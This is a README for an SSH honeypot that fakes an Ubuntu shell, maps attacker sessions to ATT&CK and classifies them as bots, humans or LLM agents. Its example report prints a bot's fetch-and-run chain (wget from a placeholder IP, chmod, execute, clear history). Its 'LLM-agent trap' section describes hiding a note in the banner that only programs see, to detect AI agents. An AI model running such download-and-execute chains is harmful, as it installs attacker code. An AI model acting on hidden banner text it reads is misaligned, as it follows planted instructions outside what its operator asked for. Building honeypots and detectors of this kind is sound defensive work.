# mirage-of-code

An SSH honeypot that serves an attacker a believable Ubuntu shell and, after the session,
explains who the attacker was: **bot**, **human**, **llm_agent** (with the optional trap) or
**unknown**, with a reason for every rule (and an `llm_agent_candidate` flag).

- **Shell:** an in-memory filesystem and a persona (hostname, kernel, users, nginx/MySQL/PHP)
  measured on a real Ubuntu host. Static output comes first; a local LLM (Ollama) answers
  only commands nothing else models, behind guardrails.
- **Logs:** Cowrie-compatible JSONL events, with keystroke timing and exec channels kept apart.
- **Report:** `mirage report` classifies a session offline from the log (mirage, Cowrie and the
  CyberLab dataset format).

Status: phase 1 is complete; phase 2 is in progress (ATT&CK mapping, honeytokens and the
LLM-agent trap done).
The full design is in [`docs/SPEC.md`](docs/SPEC.md), written in Turkish.

## Security warning

**This is a honeypot: it invites attackers in.**
- It binds to `127.0.0.1` by default. Leave it on localhost or an isolated lab network.
- Do not expose it to the internet until every item under *"İnternete açmadan önce şart"* in
  [`docs/BACKLOG.md`](docs/BACKLOG.md) is done. [`docs/deploy.md`](docs/deploy.md) has
  them as an operator checklist with a check for each. No hosting provider is selected yet, and
  with `strict_fingerprint: true` the server refuses to start until one is.
- Attacker input is never executed and never touches the real filesystem or network: `wget`
  and `curl` URLs are only logged.
- Run it as an unprivileged user.
- Binding `0.0.0.0` needs `allow_non_loopback: true`. On Windows that exposes the honeypot to
  the LAN, as it does in WSL mirrored mode.

## Install

You need Python 3.12 and [uv](https://docs.astral.sh/uv/). The steps are the same on Windows (PowerShell) and Linux:

```sh
git clone https://github.com/cyb3rkan/mirage-of-code.git
cd mirage-of-code
uv sync
cp config.example.yaml config.yaml    # PowerShell: Copy-Item config.example.yaml config.yaml
uv run mirage serve --check           # validate config and persona
```

`config.yaml` and `data/host_keys/` hold your own secrets and are git-ignored.

A Linux server runs it in Docker, the only supported way: follow
[`docs/deploy.md`](docs/deploy.md). [`docs/fingerprint.md`](docs/fingerprint.md) records how
the server compares with a real OpenSSH host under `ssh-audit` and `nmap`.

### Docker

```sh
cp deploy/config.docker.example.yaml deploy/config.yaml   # local trial: strict_fingerprint: false
docker compose build
sudo nft -f deploy/nftables/mirage-egress.nft             # Linux host: no outgoing connections
docker compose up -d --wait                               # 127.0.0.1:2222
sudo deploy/check.sh                                      # no way out? (also wants the guard: deploy.md A.3)
```

The container runs as uid 10001 with no capabilities on a read-only file system; only `/data`
(logs, host keys, honeytokens) is writable. Compose alone does **not** block outgoing traffic:
the nftables table does, and `check.sh` fails without it. What is logged about people and for
how long: [`docs/privacy.md`](docs/privacy.md) (a draft, not legal advice).

### Ollama (optional)

With `llm.model: null` the LLM fallback is off: a known program the shell does not model
prints nothing and exits 0 (and is logged as `pending`).
To turn it on:

```sh
ollama pull qwen2.5-coder:3b
```

```yaml
llm:
  base_url: http://localhost:11434
  model: qwen2.5-coder:3b
  canary: <a random string>   # e.g. python -c "import secrets; print(secrets.token_urlsafe(16))"
```

The canary is a secret placed in the prompt. An answer that leaks it is blocked. Each session
has a call budget, a token budget and a timeout, and the LLM runs one call at a time.
Interpreters (`python`, `perl`…) and natural-language arguments never reach the model.

## Run

```sh
uv run mirage serve                        # honeypot on 127.0.0.1:2222 (config.yaml)
ssh -p 2222 root@127.0.0.1                 # try it (credentials in config.yaml)

uv run mirage report --list                # recent sessions with their label
uv run mirage report <session-id>          # explain one session (a unique prefix is enough)
uv run mirage report <session-id> --json
uv run mirage report --list --log cowrie.json.gz   # a Cowrie log works too

uv run mirage logs prune --dry-run         # rotated logs older than logging.retention_days
uv run mirage logs pseudonymize --dry-run  # or keep them, with attacker addresses replaced

uv run python scripts/bot_sim.py --password <password> --mode exec    # a test bot (paramiko)
uv run python scripts/bot_sim.py --password <password> --mode shell

uv run pytest -n auto                      # tests (no SSH client, no Ollama needed)
```

`logs pseudonymize` replaces an attacker address with `ip-<16 hex digits>`, an HMAC-SHA256 of
the address keyed with `data/pseudonym_secret` (made on first use, gitignored, 0600 on POSIX;
`logging.pseudonym_secret` in `config.yaml`). The same address keeps the same pseudonym as long
as the key is the same. If the key is lost or replaced, files already changed keep their old
pseudonyms, new ones differ, and the two can no longer be matched: the command warns before it
makes a new key next to such files. A damaged key file is an error, never silently replaced. Whoever has the key can recover the addresses by trying them
all, so keep it out of shared logs (deleting it makes the pseudonyms final).

## Example report

This report comes from a `bot_sim.py --mode exec` session. Addresses and the password were
replaced with documentation values.

```text
Session 153b500f5dd9  (mirage log, sensor mirage-01)
  Source     198.51.100.23:61313 -> 192.0.2.10:2222
  Time       2026-12-19 12:59:00 UTC, 0.0 s
  Client     SSH-2.0-paramiko_5.1.0
  Logins     root / 123456 accepted
  Channel    #0 exec (no PTY): uname -a; nproc; cat /proc/cpuinfo | grep name | head -n 1
  Channel    #1 exec (no PTY): cd /tmp || cd /var/tmp; wget -q http://203.0.113.50/bins/x86.sh -O .x; chmod +x .x; ./.x; rm -f .x; history -c

Verdict: BOT  (bot 3 - human 0 (3 of 4 rules applicable))
  R1 timing      bot    median gap between 2 command lines 0.01 s (< 1.5 s)
  R2 keystrokes  n/a    no PTY: no keystroke data
  R3 client      bot    SSH library client (paramiko)
  R4 behaviour   bot    first line chains 5 commands, 0.00 s after login; exec without a PTY
Flags: -

ATT&CK (Enterprise v20.1, 5 techniques)
  T1078.003  Local Accounts                               Initial Access       A18
      A18 +0.02s login: root / 123456 accepted
  T1082      System Information Discovery                 Discovery            A01  x3
      A01 +0.02s ch 0 command: uname -a
      A01 +0.02s ch 0 command: nproc
      A01 +0.02s ch 0 command: cat /proc/cpuinfo
  T1105      Ingress Tool Transfer                        Command and Control  A20
      A20 +0.04s ch 1 command: wget -q http://203.0.113.50/bins/x86.sh -O .x
  T1222.002  Linux and Mac Permissions                    Defense Impairment   A28
      A28 +0.04s ch 1 command: chmod +x .x
  T1070.003  Clear Command History                        Stealth              A23
      A23 +0.04s ch 1 command: history -c

Commands (2)
  time       ch  route       exit  latency  input
  +0.02s     0   vfs         0     15ms     uname -a; nproc; cat /proc/cpuinfo | grep name | head -n 1
  +0.04s     1   builtin     0     0ms      cd /tmp || cd /var/tmp; wget -q http://203.0.113.50/bins/x86.sh -O .x; chmod +x .x; ./.x; rm -f .x; history -c

Downloads (logged, never fetched) (1)
  http://203.0.113.50/bins/x86.sh -> /tmp/.x
```

`mirage report --list` adds a tactic summary per session (`INI STL DEF DIS C2`, with a legend).

## ATT&CK mapping

`mirage report` maps each session to MITRE ATT&CK (Enterprise v20.1) with 37 explained rules
(`src/mirage/analysis/attack.py`). Every technique names the rule that found it and its evidence:
the command, login, download or forwarding request. A command that is not real evidence maps to
nothing (`crontab -l` is not persistence, `rm -rf *` installs nothing, `wget -O x86.sh` is not a
host name). Each rule also names the tactic the behaviour serves in context: a password login
is Initial Access, although T1078.003 belongs to four tactics. The mapping works the same on
mirage, Cowrie and CyberLab logs.

The ten most frequent techniques on one CyberLab day (2020-02-29: 71 172 sessions, 858 with
commands), counted as sessions with at least one piece of evidence:

| # | Technique | Name | Tactic | Sessions | Share |
|---|---|---|---|---:|---:|
| 1 | T1110.001 | Password Guessing | Credential Access | 12 829 | 18.0% |
| 2 | T1078.003 | Local Accounts | Initial Access | 4 469 | 6.3% |
| 3 | T1082 | System Information Discovery | Discovery | 786 | 1.1% |
| 4 | T1057 | Process Discovery | Discovery | 778 | 1.1% |
| 5 | T1083 | File and Directory Discovery | Discovery | 774 | 1.1% |
| 6 | T1059.004 | Unix Shell | Execution | 715 | 1.0% |
| 7 | T1098 | Account Manipulation | Persistence | 711 | 1.0% |
| 8 | T1033 | System Owner/User Discovery | Discovery | 711 | 1.0% |
| 9 | T1572 | Protocol Tunneling | Command and Control | 374 | 0.5% |
| 10 | T1105 | Ingress Tool Transfer | Command and Control | 58 | 0.1% |

Most sessions only guess passwords. Ranks 3 to 8 come largely from one bot family that runs
the same recon and `passwd` script in every session, and T1572 counts `direct-tcpip` requests
(the honeypot used as a proxy).

The ATT&CK data is generated by `scripts/import_attack.py` from the pinned
`enterprise-attack-20.1.json`; the script and the generated file both carry its version and
SHA-256. Nothing is fetched at run time.

© 2026 The MITRE Corporation. This work is reproduced and distributed with the permission of The MITRE Corporation.
MITRE ATT&CK and ATT&CK are registered trademarks of The MITRE Corporation; see the
[ATT&CK Terms of Use](https://attack.mitre.org/resources/legal-and-branding/terms-of-use/).

## Honeytokens

The persona carries fake credentials in the files attackers look at first:
- the MySQL `debian-sys-maint` password in `/etc/mysql/debian.cnf`;
- the shop's `DB_PASSWORD` and `API_KEY` in `/var/www/html/.env`;
- a password typed on a `mysql` line in a user's `.bash_history`.

Their values are made on the first `mirage serve` and kept in `data/honeytokens.json`
(gitignored), so no two installations share them. The honeypot answers their use as the
real server would:
- MySQL accepts the right account and password, on the command line, at
  `mysql -p`'s prompt or in the interactive `mysql>` monitor;
- SSH rejects every token, whatever the auth policy;
- `sudo` and `su` ask for a password like Ubuntu's sudo-rs and util-linux su (texts and
  delays measured on the reference VM) and never accept a token. `sudo` accepts only
  the password the SSH login was accepted with, then gives a root command or shell.

Every use and every read of a token is logged, and so is every password typed at a
prompt (`mirage.prompt.password`); those keys are never logged as typed commands. `mirage report` links all sessions that
touched the same token, even from different addresses (`links` in `--list`).

## LLM-agent trap (optional, off by default)

With `trap.enabled: true` in `config.yaml`, the login banner carries a short note that is
written and erased on the same row (`\r ESC[K`, optionally concealed or black on black): a
human on a terminal never sees it, a program reading the raw bytes does. The note gives a
MySQL login of the honeypot itself whose password is in no file; a session that uses it is
labelled `llm_agent` (rule R5), unless its keystrokes say a human typed it (flag
`trap_found_by_human`). The note never asks for anything outside the honeypot.
Every connection gets a password of its own, so an agent that reconnects for each command is
found too: the report links the session that read the note to the one that used it, and labels
both. The source address is only mentioned, never used to link (NAT).
Programs that run every command in its own exec channel never see the banner, so
`/home/deploy/notes.txt` carries a note too (`mirage.trap.shown`, location `file`). The file
is there with the trap off as well, without the note; with it on, its size, mtime and `file`
answer are the same in every session (its contents, and so its `md5sum`, are not).
Off, the report says R5 `n/a` and why. How tools show the hidden text (`cat -v`, `less -R`,
tmux) is in [`docs/fingerprint.md`](docs/fingerprint.md). Test agents:
`scripts/agent_sim.py --reader raw|screen --channel shell|exec` (`--reconnect`: a new
connection for every command; optionally `--llm MODEL` with a local Ollama).

## Architecture

```
src/mirage/
  ssh/        AsyncSSH server: auth policy, channels, PTY input (keystrokes, paste, Ctrl+C)
  engine/     the fake shell: own lexer/parser (no bashlex: GPLv3), builtins, programs,
              in-memory VFS (PurePosixPath), process/service model,
              LLM fallback (Ollama, prompt, output filter)
  persona/    the single source of truth for the host (files, users, versions, error texts)
  storage/    every event as Cowrie-compatible JSONL; rotation, retention, pseudonyms
  sources.py  bounded per-address state: open connections, LLM budget, place in the queue
  analysis/   offline: log -> features -> rules R1-R5 -> verdict, ATT&CK, honeytokens -> report
  render.py   escapes every attacker-derived string shown to the operator
```

- `engine/` never imports `ssh/`, so the shell is tested without a network.
- The LLM sits behind a `LLMBackend` protocol, and tests use a fake.
- `analysis/` runs only on logs and never during a session.
- All settings come from `config.yaml`, validated with pydantic.

**Classifier rules**
- **R1:** think time between command lines.
- **R2:** keystroke pattern (whole lines vs. key by key, corrections, Tab, resizes).
- **R3:** client library banner.
- **R4:** behaviour: a payload chain right after login, exec without a PTY, steps that follow
  earlier output, corrected typos.

R1 and R3 were calibrated on two days of the CyberLab honeynet dataset (Zenodo 3687527, CC BY 4.0),
which also gave the ATT&CK table above.

## License

MIT, see [LICENSE](LICENSE). No GPL dependencies are used, so the MIT terms also hold for
distributed builds (e.g. container images).
